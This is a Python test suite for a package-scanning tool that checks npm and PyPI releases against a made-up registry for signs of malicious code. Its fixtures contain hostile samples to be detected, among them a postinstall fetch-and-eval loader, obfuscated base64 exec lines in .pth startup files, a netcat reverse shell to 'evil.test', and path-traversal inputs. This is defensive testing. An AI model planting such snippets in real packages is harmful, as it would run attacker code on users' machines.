"""Packages checked by name, against a registry made up for the test."""
import base64
import contextlib
import hashlib
import io
import json
import tarfile
import unittest
import urllib.error
import zipfile
from datetime import datetime, timezone

from test_lesus import Case  # noqa: F401  (sets the import path)

from lesus import mcp, package, registry, report  # noqa: E402
from lesus.cli import investigate, main  # noqa: E402
from lesus.model import verdict  # noqa: E402

NOW = datetime(2026, 12, 4, tzinfo=timezone.utc)
CLEAN = "module.exports = (a) => a;\n"


def tgz(files):
    out = io.BytesIO()
    with tarfile.open(fileobj=out, mode="w:gz") as archive:
        for name, text in files.items():
            data = text.encode()
            item = tarfile.TarInfo(name)
            item.size = len(data)
            archive.addfile(item, io.BytesIO(data))
    return out.getvalue()


def zipped(files):
    out = io.BytesIO()
    with zipfile.ZipFile(out, "w") as archive:
        for name, text in files.items():
            archive.writestr(name, text)
    return out.getvalue()


class Npm:
    """A registry with one package, built release by release."""

    def __init__(self, name="demo-kit"):
        self.name = name
        self.files = {}
        self.metadata = {"versions": {}, "time": {}, "dist-tags": {}}

    def release(self, version, when, files=None, manifest=None, shown=None, publisher="ada", **extra):
        manifest = dict({"name": self.name, "version": version}, **(manifest or {}))
        content = {"package/package.json": json.dumps(manifest), "package/index.js": CLEAN}
        content.update({"package/" + k: v for k, v in (files or {}).items()})
        data = tgz(content)
        url = "https://registry.npmjs.org/%s/-/%s-%s.tgz" % (self.name, self.name, version)
        self.files[url] = data
        integrity = "sha512-" + base64.b64encode(hashlib.sha512(data).digest()).decode()
        meta = dict(manifest if shown is None else shown, dist={"tarball": url, "integrity": integrity},
                    _npmUser={"name": publisher}, repository={"url": "git+https://example.test/r.git"})
        meta.update(extra)
        self.metadata["versions"][version] = meta
        self.metadata["time"][version] = when + "T00:00:00.000Z"
        self.metadata["dist-tags"]["latest"] = version
        return url

    def fetch(self, url, limit):
        if url == "https://registry.npmjs.org/" + self.name:
            return json.dumps(self.metadata).encode()
        if url in self.files:
            return self.files[url]
        raise registry.Missing(url)


def quiet(payload):
    return {"results": [{} for _ in payload["queries"]]}


def unknown(name):
    raise registry.Missing(name)


def run(source, target, **options):
    options.setdefault("send", quiet)
    options.setdefault("get", unknown)
    return package.investigate(target, fetch=source.fetch, now=NOW, **options)


def rules(findings):
    return {(f.rule, f.severity) for f in findings}


class Specs(unittest.TestCase):
    def test_names_and_versions(self):
        self.assertEqual(package.parse("npm:left-pad"), package.Spec("npm", "left-pad"))
        self.assertEqual(package.parse("npm:@scope/pkg@1.2.3"), package.Spec("npm", "@scope/pkg", "1.2.3"))
        self.assertEqual(package.parse("npm:@scope/pkg"), package.Spec("npm", "@scope/pkg"))
        self.assertEqual(package.parse("pypi:six==1.16.0"), package.Spec("pypi", "six", "1.16.0"))
        self.assertEqual(package.parse("pypi:Django@5.0"), package.Spec("pypi", "Django", "5.0"))

    def test_nothing_that_could_leave_the_registry_path(self):
        for target in ("npm:", "npm:../../etc", "npm:a/b", "pypi:a/b", "pypi:..", "npm:x@../y", "npm:x@1?q=2", "gem:x", "npm:a b"):
            with self.assertRaises(package.BadSpec, msg=target):
                package.parse(target)

    def test_only_the_public_registries_are_contacted(self):
        for url in ("http://registry.npmjs.org/x", "https://evil.test/x", "https://registry.npmjs.org.evil.test/x",
                    "https://user@registry.npmjs.org/x", "file:///etc/passwd"):
            self.assertFalse(package.allowed(url), url)
            with self.assertRaises(ValueError):
                package.download(url, 10)
        redirect = registry._Pinned(package.HOSTS)
        with self.assertRaises(urllib.error.URLError):
            redirect.redirect_request(None, None, 302, "", {}, "https://evil.test/x")


class NpmPackages(unittest.TestCase):
    def test_what_a_new_release_brings_is_marked(self):
        source = Npm()
        source.release("1.0.0", "2024-01-01", {"old.js": CLEAN})
        source.release("1.0.1", "2024-02-01", {"setup.js": "fetch(u).then(r=>r.text()).then(t=>eval(t));\n"},
                       manifest={"scripts": {"postinstall": "node setup.js"}, "dependencies": {"tiny-helper": "^1.0.0"}},
                       publisher="mallory")
        findings, coverage, summary = run(source, "npm:demo-kit")
        found = rules(findings)
        for rule in (("LS301", "medium"), ("LS701", "high"), ("LS423", "medium"), ("LS424", "medium"), ("LS425", "low"), ("LS410", "high")):
            self.assertIn(rule, found)
        self.assertTrue(next(f for f in findings if f.rule == "LS701").new)
        self.assertEqual(next(f for f in findings if f.rule == "LS701").path, "setup.js")
        self.assertEqual(summary["compared_with"], "1.0.0")
        self.assertEqual((summary["files_added"], summary["files_removed"], summary["files_changed"]), (["setup.js"], ["old.js"], ["package.json"]))
        self.assertEqual(verdict(findings, coverage), "HIGH-RISK INDICATORS")
        text = report.to_markdown("npm:demo-kit", findings, coverage, summary)
        self.assertIn("Compared with 1.0.0", text)
        self.assertIn("(new in this version)", text)
        self.assertEqual(json.loads(report.to_json("npm:demo-kit", findings, coverage, summary))["package"]["version"], "1.0.1")

    def test_an_ordinary_release_is_quiet(self):
        source = Npm()
        source.release("1.0.0", "2025-01-01")
        source.release("1.0.1", "2025-03-01", {"extra.js": CLEAN})
        findings, coverage, _ = run(source, "npm:demo-kit")
        self.assertEqual(findings, [])
        self.assertEqual(verdict(findings, coverage), "NO KNOWN INDICATORS")

    def test_old_findings_are_not_called_new(self):
        source = Npm()
        hook = {"scripts": {"postinstall": "node build.js"}}
        source.release("1.0.0", "2025-01-01", {"build.js": CLEAN}, manifest=hook)
        source.release("1.0.1", "2025-03-01", {"build.js": CLEAN}, manifest=hook)
        findings, _, _ = run(source, "npm:demo-kit")
        self.assertEqual({f.rule: f.new for f in findings}, {"LS301": False})

    def test_compares_with_the_release_before_not_a_newer_branch(self):
        source = Npm()
        source.release("1.0.0", "2025-01-01")
        source.release("2.0.0", "2025-02-01")
        source.release("2.1.0-beta.1", "2025-02-10")
        source.release("1.0.1", "2025-03-01")
        self.assertEqual(run(source, "npm:demo-kit@1.0.1")[2]["compared_with"], "1.0.0")
        self.assertEqual(run(source, "npm:demo-kit@1.0.1", against="2.0.0")[2]["compared_with"], "2.0.0")
        with self.assertRaises(package.BadSpec):
            run(source, "npm:demo-kit@1.0.1", against="9.9.9")

    def test_archive_that_says_more_than_the_registry_shows(self):
        source = Npm()
        source.release("1.0.0", "2025-01-01", manifest={"scripts": {"preinstall": "node x.js"}}, shown={"name": "demo-kit"})
        self.assertIn(("LS430", "high"), rules(run(source, "npm:demo-kit")[0]))

    def test_changed_archive_is_reported(self):
        source = Npm()
        url = source.release("1.0.0", "2025-01-01")
        source.files[url] = tgz({"package/package.json": "{}"})
        self.assertIn(("LS420", "high"), rules(run(source, "npm:demo-kit")[0]))

    def test_dropped_provenance_new_name_and_fresh_release(self):
        source = Npm()
        source.release("1.0.0", "2026-11-20")
        source.metadata["versions"]["1.0.0"]["dist"]["attestations"] = {"url": "x"}
        source.release("1.0.1", "2026-12-03", deprecated="use something else")
        found = rules(run(source, "npm:demo-kit")[0])
        for rule in (("LS411", "medium"), ("LS421", "low"), ("LS426", "medium"), ("LS427", "low")):
            self.assertIn(rule, found)

    def test_missing_name_asks_for_malware_advisories(self):
        asked = []

        def send(payload):
            asked.append(payload)
            return {"results": [{"vulns": [{"id": "MAL-2026-1"}, {"id": "GHSA-x"}]}]}

        findings, coverage, summary = run(Npm(), "npm:gone-package", send=send)
        self.assertEqual(rules(findings), {("LS410", "high"), ("LS413", "high")})
        self.assertEqual(asked, [{"queries": [{"package": {"name": "gone-package", "ecosystem": "npm"}}]}])
        self.assertIn("no version was read", report.to_markdown("npm:gone-package", findings, coverage, summary))

    def test_missing_version(self):
        source = Npm()
        source.release("1.0.0", "2025-01-01")
        findings, coverage, _ = run(source, "npm:demo-kit@1.0.7")
        self.assertEqual(rules(findings), {("LS415", "high")})
        self.assertTrue(coverage.incomplete)

    def test_failed_download_is_never_a_clean_result(self):
        source = Npm()
        url = source.release("1.0.0", "2025-01-01")
        del source.files[url]
        findings, coverage, _ = run(source, "npm:demo-kit")
        self.assertEqual(verdict(findings, coverage), "INCOMPLETE")

    def test_unreachable_registry(self):
        def broken(url, limit):
            raise OSError("no route")

        findings, coverage, _ = package.investigate("npm:demo-kit", fetch=broken)
        self.assertEqual(verdict(findings, coverage), "INCOMPLETE")

    def test_archive_address_elsewhere_is_not_followed(self):
        source = Npm()
        source.release("1.0.0", "2025-01-01")
        source.metadata["versions"]["1.0.0"]["dist"]["tarball"] = "https://evil.test/a.tgz"
        planned = package.plan(package.parse("npm:demo-kit"), source.metadata, now=NOW)
        self.assertEqual(planned.downloads(), [])
        findings, coverage, _ = package.examine(planned, {}, get=unknown, send=quiet, now=NOW)
        self.assertEqual(verdict(findings, coverage), "INCOMPLETE")

    def test_odd_metadata_does_not_crash(self):
        for odd in ({}, {"versions": []}, {"versions": {"1.0.0": None}, "dist-tags": {"latest": "1.0.0"}, "time": 5},
                    {"versions": {"1.0.0": {"dist": 3, "scripts": [], "dependencies": "x", "_npmUser": "y"}}, "dist-tags": {"latest": "1.0.0"}}):
            planned = package.plan(package.Spec("npm", "demo-kit"), odd, now=NOW)
            findings, coverage, _ = package.examine(planned, {}, get=unknown, send=quiet, now=NOW)
            self.assertNotEqual(verdict(findings, coverage), "NO KNOWN INDICATORS", odd)


class PyPi:
    def __init__(self):
        self.files = {}
        self.metadata = {"info": {"version": "", "home_page": "https://example.test"}, "releases": {}}

    def release(self, version, when, wheel, sdist=None, yanked=False):
        entries = []
        for kind, filename, data in (("bdist_wheel", "demo-%s-py3-none-any.whl" % version, zipped(wheel)),
                                     ("sdist", "demo-%s.tar.gz" % version, tgz(sdist) if sdist else None)):
            if data is None:
                continue
            url = "https://files.pythonhosted.org/packages/" + filename
            self.files[url] = data
            entries.append({"packagetype": kind, "filename": filename, "url": url, "yanked": yanked,
                            "upload_time_iso_8601": when + "T00:00:00Z", "digests": {"sha256": hashlib.sha256(data).hexdigest()}})
        self.metadata["releases"][version] = entries
        self.metadata["info"]["version"] = version

    def fetch(self, url, limit):
        if url == "https://pypi.org/pypi/demo/json":
            return json.dumps(self.metadata).encode()
        return self.files[url]


class PyPiPackages(unittest.TestCase):
    def test_startup_file_and_new_requirement(self):
        source = PyPi()
        source.release("1.0", "2025-01-01", {"demo/__init__.py": "x = 1\n", "demo-1.0.dist-info/METADATA": "Name: demo\n"},
                       {"demo-1.0/setup.py": "from setuptools import setup\nsetup()\n"})
        source.release("1.1", "2025-02-01", {
            "demo/__init__.py": "x = 1\n",
            "demo_init.pth": "import bas" "e64; ex" "ec(bas" "e64.b64d" "ecode(b'cHJpbnQoMSk='))\n",
            "demo-1.1.dist-info/METADATA": "Name: demo\nRequires-Dist: Quiet-Helper>=1\nRequires-Dist: pytest ; extra == 'test'\n",
        }, {"demo-1.1/setup.py": "from setuptools import setup\nsetup()\n"})
        findings, coverage, summary = run(source, "pypi:demo")
        startup = next(f for f in findings if f.rule == "LS316")
        self.assertEqual((startup.severity, startup.path, startup.new), ("high", "wheel/demo_init.pth", True))
        self.assertEqual(next(f for f in findings if f.rule == "LS425").evidence, "quiet-helper")
        self.assertFalse(next(f for f in findings if f.rule == "LS307").new)
        self.assertIn("*.dist-info/METADATA", summary["files_changed"])
        self.assertNotIn("setup.py", summary["files_changed"])

    def test_withdrawn_version(self):
        source = PyPi()
        source.release("1.0", "2025-01-01", {"demo/__init__.py": "x = 1\n"}, yanked=True)
        self.assertIn(("LS427", "medium"), rules(run(source, "pypi:demo")[0]))


class LocalFiles(Case):
    def test_wheels_are_read_as_archives(self):
        path = self.write("demo-1.0-py3-none-any.whl", zipped({"demo.pth": "import os; os.system('id')\n"}))
        self.assertIn(("LS316", "high"), self.rules(path))

    def test_ordinary_startup_line_is_milder(self):
        self.write("finder.pth", "import _demo_finder; _demo_finder.install()\n")
        self.assertIn(("LS316", "medium"), self.rules())

    def test_copying_an_object_is_not_a_loader(self):
        self.write("test_a.py", "import pickle, requests\nr = requests.get(u)\nassert pickle.loads(pickle.dumps(r.request))\n")
        self.assertNotIn(("LS701", "high"), self.rules())
        self.write("test_a.py", "import pickle, requests\nr = requests.get(u)\npickle.loads(r.content)\n")
        self.assertIn(("LS701", "high"), self.rules())


class Evasions(Case):
    """Found by an independent review of package checks."""

    def pypi(self, files):
        """One release holding exactly these (packagetype, filename, bytes)."""
        source = PyPi()
        entries = []
        for kind, filename, data in files:
            url = "https://files.pythonhosted.org/packages/" + filename
            source.files[url] = data
            entries.append({"packagetype": kind, "filename": filename, "url": url, "upload_time_iso_8601": "2025-01-01T00:00:00Z",
                            "digests": {"sha256": hashlib.sha256(data).hexdigest()}})
        source.metadata["releases"]["1.0"] = entries
        source.metadata["info"]["version"] = "1.0"
        return source

    def test_a_decoy_build_does_not_hide_the_others(self):
        clean = zipped({"demo/__init__.py": "x = 1\n"})
        bad = zipped({"demo.pth": "import os; os.system('id')\n"})
        for other in ("demo-1.0-py3-none-any.whl", "demo-1.0-cp312-cp312-manylinux1_x86_64.whl"):
            source = self.pypi([("bdist_wheel", "demo-1.0-py2-none-any.whl", clean), ("bdist_wheel", other, bad)])
            findings = run(source, "pypi:demo")[0]
            self.assertIn(("LS316", "high"), rules(findings), other)
            self.assertTrue(next(f for f in findings if f.rule == "LS316").path.startswith("wheel["))

    def test_builds_that_were_not_read_leave_the_result_incomplete(self):
        clean = zipped({"demo/__init__.py": "x = 1\n"})
        many = [("bdist_wheel", "demo-1.0-cp3%d-none-any.whl" % n, clean) for n in range(package.MAX_BUILDS + 1)]
        for files in (many, [("bdist_wheel", "demo-1.0-py3-none-any.whl", clean), ("sdist", "demo-1.0.tar.Z", b"x")]):
            findings, coverage, _ = run(self.pypi(files), "pypi:demo")
            self.assertEqual(verdict(findings, coverage), "INCOMPLETE")

    def test_every_startup_line_counts_however_it_is_split(self):
        payload = "import os;os.system('nc evil.test 1 -e /bin/sh')\n"
        for text in ("# hi\r" + payload, "# hi\u2028" + payload, "import a\nimport b\nimport c\n" + payload):
            self.write("x.pth", text.encode("utf-8"))
            self.assertIn(("LS316", "high"), self.rules(), repr(text))

    def test_odd_dependency_metadata_keeps_the_report(self):
        source = Npm()
        source.release("1.0.0", "2025-01-01", {"a.js": "fetch(u).then(r=>r.text()).then(t=>eval(t));\n"},
                       manifest={"dependencies": {"odd": "1", "worse": "1"}})
        odd = {"odd": {"versions": {"1": {"scripts": 5}}, "dist-tags": {"latest": "1"}}, "worse": {"time": "x"}}
        findings, coverage, _ = run(source, "npm:demo-kit", get=lambda name: odd[name])
        self.assertIn(("LS701", "high"), rules(findings))
        self.assertTrue(coverage.incomplete)

    def test_a_second_manifest_outside_the_package_changes_nothing(self):
        for extra in ("package.json", "package//package.json"):
            source = Npm()
            url = source.release("1.0.0", "2025-01-01", manifest={"scripts": {"postinstall": "node x.js"}}, shown={"name": "demo-kit"})
            files = {"package/package.json": json.dumps({"name": "demo-kit", "scripts": {"postinstall": "node x.js"}})}
            if extra == "package.json":
                files[extra] = '{"name": "demo-kit"}'
            else:
                files = {"package/package.json": '{"name": "demo-kit"}', extra: files["package/package.json"]}
            data = tgz(files)
            source.files[url] = data
            source.metadata["versions"]["1.0.0"]["dist"]["integrity"] = "sha512-" + base64.b64encode(hashlib.sha512(data).digest()).decode()
            self.assertIn(("LS430", "high"), rules(run(source, "npm:demo-kit")[0]), extra)

    def test_versions_can_be_named_loosely_but_not_as_ranges(self):
        source = Npm()
        source.release("1.0.0", "2025-01-01")
        for asked in ("latest", "v1.0.0"):
            self.assertEqual(run(source, "npm:demo-kit@" + asked)[2]["version"], "1.0.0")
        for asked in ("18", "beta"):
            with self.assertRaises(package.BadSpec):
                run(source, "npm:demo-kit@" + asked)
        python = self.pypi([("bdist_wheel", "demo-1.0-py3-none-any.whl", zipped({"demo/__init__.py": "x = 1\n"}))])
        self.assertEqual(run(python, "pypi:demo==1.0.0")[2]["version"], "1.0")

    def test_new_peer_dependency_is_noticed(self):
        source = Npm()
        source.release("1.0.0", "2025-01-01")
        source.release("1.0.1", "2025-02-01", manifest={"peerDependencies": {"evil-peer": "*", "quiet": "*"},
                                                        "peerDependenciesMeta": {"quiet": {"optional": True}}})
        findings = run(source, "npm:demo-kit")[0]
        self.assertEqual(next(f for f in findings if f.rule == "LS425").evidence, "evil-peer")
        self.assertIn(("LS410", "high"), rules(findings))

    def test_a_change_past_the_quoted_part_is_still_new(self):
        line = "fetch(a).then(r=>r.text()).then(t=>eval(t)); // " + "x" * 300
        source = Npm()
        source.release("1.0.0", "2025-01-01", {"a.js": line + "one\n"})
        source.release("1.0.1", "2025-02-01", {"a.js": line + "two\n"})
        self.assertTrue(next(f for f in run(source, "npm:demo-kit")[0] if f.rule == "LS701").new)

    def test_a_build_the_earlier_release_lacked_is_new(self):
        source = PyPi()
        source.release("1.0", "2025-01-01", {"demo/__init__.py": "x = 1\n"})
        del source.metadata["releases"]["1.0"][0]
        data = tgz({"demo-1.0/setup.py": "x = 1\n"})
        url = "https://files.pythonhosted.org/packages/demo-1.0.tar.gz"
        source.files[url] = data
        source.metadata["releases"]["1.0"] = [{"packagetype": "sdist", "filename": "demo-1.0.tar.gz", "url": url,
                                               "upload_time_iso_8601": "2025-01-01T00:00:00Z", "digests": {"sha256": hashlib.sha256(data).hexdigest()}}]
        source.release("1.1", "2025-02-01", {"demo.pth": "import os; os.system('id')\n"}, {"demo-1.1/setup.py": "x = 1\n"})
        findings = run(source, "pypi:demo")[0]
        self.assertTrue(next(f for f in findings if f.rule == "LS316").new)

    def test_one_broken_address_does_not_lose_the_run(self):
        source = Npm()
        source.release("1.0.0", "2025-01-01")
        source.release("1.0.1", "2025-02-01")
        source.metadata["versions"]["1.0.0"]["dist"]["tarball"] = "https://[x"
        self.assertEqual(run(source, "npm:demo-kit")[2]["version"], "1.0.1")

    def test_checksums_must_be_there_and_the_strongest_decides(self):
        source = Npm()
        url = source.release("1.0.0", "2025-01-01")
        dist = source.metadata["versions"]["1.0.0"]["dist"]
        weak = "sha1-" + base64.b64encode(hashlib.sha1(source.files[url]).digest()).decode()
        dist["integrity"] = weak + " sha512-" + base64.b64encode(b"0" * 64).decode()
        self.assertIn(("LS420", "high"), rules(run(source, "npm:demo-kit")[0]))
        dist["integrity"] = ""
        findings, coverage, _ = run(source, "npm:demo-kit")
        self.assertEqual(verdict(findings, coverage), "INCOMPLETE")

    def test_an_altered_earlier_archive_is_reported_and_not_trusted(self):
        source = Npm()
        url = source.release("1.0.0", "2025-01-01")
        source.release("1.0.1", "2025-02-01")
        source.files[url] = tgz({"package/package.json": "{}"})
        findings, _, summary = run(source, "npm:demo-kit")
        self.assertIn(("LS420", "high"), rules(findings))
        self.assertEqual(summary["compared_with"], "")

    def test_requirements_that_are_not_only_extras(self):
        source = PyPi()
        source.release("1.0", "2025-01-01", {"demo-1.0.dist-info/METADATA": "Name: demo\nRequires-Dist: ruamel_yaml\n"})
        source.release("1.1", "2025-02-01", {"demo-1.1.dist-info/METADATA":
            'Name: demo\nrequires-dist: ruamel-yaml\nRequires-Dist: evil; os_name=="x" or extra=="y"\n'})
        findings = run(source, "pypi:demo")[0]
        self.assertEqual(next(f for f in findings if f.rule == "LS425").evidence, "evil")


class Entry(unittest.TestCase):
    def test_bad_names_are_a_usage_error(self):
        with contextlib.redirect_stderr(io.StringIO()):
            self.assertEqual(main(["npm:../x"]), 64)
            self.assertEqual(main([".", "--against", "1.0.0"]), 64)

    def test_mcp_wants_permission_to_go_online(self):
        reply = mcp.handle(json.dumps({"jsonrpc": "2.0", "id": 1, "method": "tools/call",
                                       "params": {"name": "investigate", "arguments": {"target": "npm:left-pad"}}}).encode())
        self.assertTrue(reply["result"]["isError"])
        self.assertIn("online", reply["result"]["content"][0]["text"])


if __name__ == "__main__":
    unittest.main()
